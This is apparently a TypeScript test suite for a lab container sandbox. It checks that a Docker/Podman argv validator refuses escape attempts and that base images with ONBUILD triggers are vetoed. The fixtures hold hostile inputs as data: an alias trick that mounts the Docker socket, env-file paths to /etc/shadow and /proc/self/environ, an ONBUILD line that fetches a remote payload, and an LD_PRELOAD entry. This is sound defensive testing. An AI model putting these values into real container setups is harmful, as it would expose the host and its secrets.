/**
 * C58 seam-audit hardening: `--mount` alias canonicalisation (no `source=/ok,src=/docker.sock` bypass), the exact
 * c58 build forms the SANDBOX-RULE grammar admits, the base-image `ONBUILD` veto `planLabImageBuild` applies to every
 * `LabRunner` build, and mixed-case env keys. Every engine fake re-checks each argv against the real grammar, so a
 * build argv the monitor would refuse fails here too.
 */
import assert from 'node:assert/strict'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import type { TestContext } from 'node:test'
import { planLabImageBuild } from '../src/server/runtime/lab/lab-build-executor.ts'
import { isForbiddenLabEnvEntry, SAFE_ENV_KEY } from '../src/server/runtime/lab/lab-proxy-spec.ts'
import { stageSanitizedRepo } from '../src/server/runtime/lab/lab-runner-repo-sandbox.ts'
import {
  LAB_BUILDKIT_SECCOMP_PROFILE_PATH,
  assertSandboxRuleArgv,
  type SandboxRuleRole,
} from '../src/server/runtime/lab/sandbox-rule.ts'

const HARDENED = [
  '--network',
  'kovo-lab-net',
  '--user',
  '1000:1000',
  '--cap-drop',
  'ALL',
  '--security-opt',
  'no-new-privileges',
]

function run(extra: readonly string[], base: readonly string[] = HARDENED): string[] {
  return ['run', ...base, ...extra, 'img:1']
}

function scratch(t: TestContext, prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  return dir
}

test('--mount aliases canonicalise: a second alias of one field is refused, a lone alias is still checked', () => {
  for (const spec of [
    'type=bind,source=/tmp/ok,src=/var/run/docker.sock,target=/x',
    'type=bind,src=/tmp/ok,source=/var/run/docker.sock,target=/x',
    'type=bind,source=/tmp/ok,target=/a,dst=/b',
    'type=bind,source=/tmp/ok,destination=/a,target=/b',
    'type=bind,source=/tmp/ok,target=/a,readonly,ro',
  ]) {
    assert.throws(() => assertSandboxRuleArgv(run(['--mount', spec]), 'lab'), /repeated/, spec)
  }
  assert.throws(
    () =>
      assertSandboxRuleArgv(run(['--mount', 'type=bind,src=/var/run/docker.sock,dst=/s']), 'lab'),
    /engine socket/,
  )
  assert.equal(
    assertSandboxRuleArgv(run(['--mount', 'type=bind,src=/tmp/ok,dst=/x,ro']), 'lab'),
    'run',
  )
  for (const source of [
    '/run/user/1000/podman',
    '/var/run/user/1000/podman',
    '/run/docker/containerd',
    '/run/docker',
  ]) {
    assert.throws(
      () => assertSandboxRuleArgv(run(['--mount', `type=bind,source=${source},target=/x`]), 'lab'),
      /engine socket/,
      source,
    )
  }
})

test('c58 forms: --env-file scratch, reviewed seccomp profile, image load, bounded logs', () => {
  assert.equal(assertSandboxRuleArgv(run(['--env-file', '/srv/kovo/run/app.env']), 'lab'), 'run')
  for (const path of [
    '/etc/shadow.env',
    '//etc/x.env',
    '/proc/self/environ',
    '/var/run/docker.sock',
    '/run/user/1000/podman/x.env',
    'rel/app.env',
    '/srv/../etc/x.env',
    '/',
  ]) {
    assert.throws(() => assertSandboxRuleArgv(run(['--env-file', path]), 'lab'), /env-file/, path)
  }

  const seccomp = ['--security-opt', `seccomp=${LAB_BUILDKIT_SECCOMP_PROFILE_PATH}`]
  assert.equal(assertSandboxRuleArgv(run(seccomp), 'lab'), 'run')
  assert.throws(() => assertSandboxRuleArgv(run(seccomp), 'relay'), /relay/)
  for (const value of ['seccomp=unconfined', 'seccomp=/tmp/evil.json', 'apparmor=unconfined']) {
    assert.throws(
      () => assertSandboxRuleArgv(run(['--security-opt', value]), 'lab'),
      /security-opt/,
    )
  }
  // A seccomp profile never stands in for no-new-privileges.
  const withoutNnp = HARDENED.slice(0, -2)
  assert.throws(() => assertSandboxRuleArgv(run(seccomp, withoutNnp), 'lab'), /no-new-privileges/)

  assert.equal(
    assertSandboxRuleArgv(['--config', '/d', 'image', 'load', '--input', '/out/image.tar'], 'lab'),
    'image',
  )
  assert.throws(() => assertSandboxRuleArgv(['image', 'load'], 'lab'), /--input/)
  assert.throws(
    () => assertSandboxRuleArgv(['image', 'load', '--input', '/var/run/docker.sock'], 'lab'),
    /engine socket/,
  )
  assert.equal(assertSandboxRuleArgv(['logs', '--tail', '200', 'c1'], 'lab'), 'logs')
  assert.throws(() => assertSandboxRuleArgv(['logs', 'c1'], 'lab'), /--tail/)
  assert.throws(() => assertSandboxRuleArgv(['logs', '--follow', '--tail', '1', 'c1'], 'lab'))
})

/** Engine fake for the ONBUILD veto; `local` lists the base refs already present in the local image store. */
async function planWith(
  t: TestContext,
  dockerfile: string,
  onBuild: (ref: string) => string,
  local: (ref: string) => boolean = () => true,
) {
  const repo = scratch(t, 'kovo-c58-onbuild-repo-')
  writeFileSync(join(repo, 'Dockerfile'), dockerfile)
  const stage = stageSanitizedRepo(
    repo,
    'kovo-c58-onbuild-ctx-',
    scratch(t, 'kovo-c58-onbuild-stage-'),
  )
  const calls: string[][] = []
  const pulled = new Set<string>()
  const docker = async (argv: string[], _signal?: AbortSignal, role?: SandboxRuleRole) => {
    assertSandboxRuleArgv(argv, role ?? 'lab')
    calls.push(argv)
    const ref = argv.at(-1) ?? ''
    if (argv.includes('pull')) {
      pulled.add(ref)
      return ''
    }
    if (!local(ref) && !pulled.has(ref)) throw new Error(`Error: No such image: ${ref}`)
    return `${onBuild(ref)}\n`
  }
  const result = planLabImageBuild({
    build: {
      dockerfile: join(stage.dir, 'Dockerfile'),
      imageName: 'kovo-lab-img-onbuild:local',
      contextDir: stage.dir,
      runId: 'run-c58-onbuild',
    },
    resolveHost: async () => ['93.184.216.34'],
    docker,
    signal: AbortSignal.timeout(3_000),
  })
  return { result, calls }
}

const ONBUILD_INSPECT = ['image', 'inspect', '--format', '{{json .Config.OnBuild}}']

test('ONBUILD veto: the local base image is inspected; one with inherited triggers refuses the build', async t => {
  const poisoned = await planWith(t, 'FROM acme/base:1\nRUN true\n', () =>
    JSON.stringify(['ADD http://10.0.0.5/payload /payload']),
  )
  await assert.rejects(poisoned.result, /acme\/base:1.*1 ONBUILD trigger/)
  const [inspect] = poisoned.calls
  assert.equal(poisoned.calls.length, 1, 'a base present locally is never re-pulled')
  assert.equal(inspect?.[0], '--config')
  assert.deepEqual(inspect?.slice(2), [...ONBUILD_INSPECT, 'acme/base:1'])
  const configJson = readFileSync(join(inspect?.[1] ?? '', 'config.json'), 'utf8')
  assert.deepEqual(JSON.parse(configJson), { auths: {} }, 'inspections and pulls are anonymous')

  // Stage aliases and `scratch` are never inspected; null and [] OnBuild both pass.
  const clean = await planWith(
    t,
    'ARG V=24\nFROM node:${V}-slim AS deps\nFROM deps\nFROM scratch\nCOPY --from=deps /a /a\n',
    ref => (ref === 'node:24-slim' ? 'null' : '[]'),
  )
  const argv = await clean.result
  assert.deepEqual(argv.slice(2, 3), ['build'])
  assert.deepEqual(
    clean.calls.filter(call => call.includes('inspect')).map(call => call.at(-1)),
    ['node:24-slim'],
  )

  const variable = await planWith(t, 'FROM library/node:${UNSET}\n', () => 'null')
  await assert.rejects(variable.result, /variable/)
  assert.equal(variable.calls.length, 0)

  // Empty or undecodable inspect stdout never proves "no triggers": refused with the ref, never a bare SyntaxError.
  const empty = await planWith(t, 'FROM acme/base:1\n', () => '')
  await assert.rejects(empty.result, (err: unknown) => {
    assert.ok(err instanceof Error && !(err instanceof SyntaxError))
    assert.match(err.message, /acme\/base:1.*empty \.Config\.OnBuild output.*refused/)
    return true
  })
  const garbled = await planWith(t, 'FROM acme/base:1\n', () => '<html>')
  await assert.rejects(garbled.result, (err: unknown) => {
    assert.ok(err instanceof Error && err.cause instanceof SyntaxError)
    assert.match(err.message, /acme\/base:1.*undecodable/)
    return true
  })
})

test('ONBUILD veto: a base absent locally is pulled anonymously, then inspected; a failed pull names both causes', async t => {
  const absent = await planWith(
    t,
    'FROM acme/base:1\n',
    () => '["RUN id"]',
    () => false,
  )
  await assert.rejects(absent.result, /ONBUILD/)
  assert.deepEqual(
    absent.calls.map(call => call.slice(2)),
    [
      [...ONBUILD_INSPECT, 'acme/base:1'],
      ['pull', '--quiet', 'acme/base:1'],
      [...ONBUILD_INSPECT, 'acme/base:1'],
    ],
  )
  assert.equal(
    absent.calls[1]?.[1],
    absent.calls[0]?.[1],
    'the pull runs under the same anonymous config',
  )

  const repo = scratch(t, 'kovo-c58-onbuild-repo-')
  writeFileSync(join(repo, 'Dockerfile'), 'FROM acme/private:1\n')
  const stage = stageSanitizedRepo(
    repo,
    'kovo-c58-onbuild-ctx-',
    scratch(t, 'kovo-c58-onbuild-stage-'),
  )
  const unpullable = planLabImageBuild({
    build: {
      dockerfile: join(stage.dir, 'Dockerfile'),
      imageName: 'kovo-lab-img-onbuild:local',
      contextDir: stage.dir,
      runId: 'run-c58-onbuild',
    },
    resolveHost: async () => ['93.184.216.34'],
    docker: async argv => {
      throw new Error(argv.includes('pull') ? 'pull access denied' : 'No such image')
    },
    signal: AbortSignal.timeout(3_000),
  })
  await assert.rejects(
    unpullable,
    /not present locally \(No such image\).*pull failed: pull access denied/,
  )
})

test('mixed-case OSS env keys are admitted; loader keys stay forbidden', () => {
  assert.ok(SAFE_ENV_KEY.test('GITEA__database__DB_TYPE'))
  assert.ok(isForbiddenLabEnvEntry('LD_PRELOAD', '/tmp/x.so'))
})
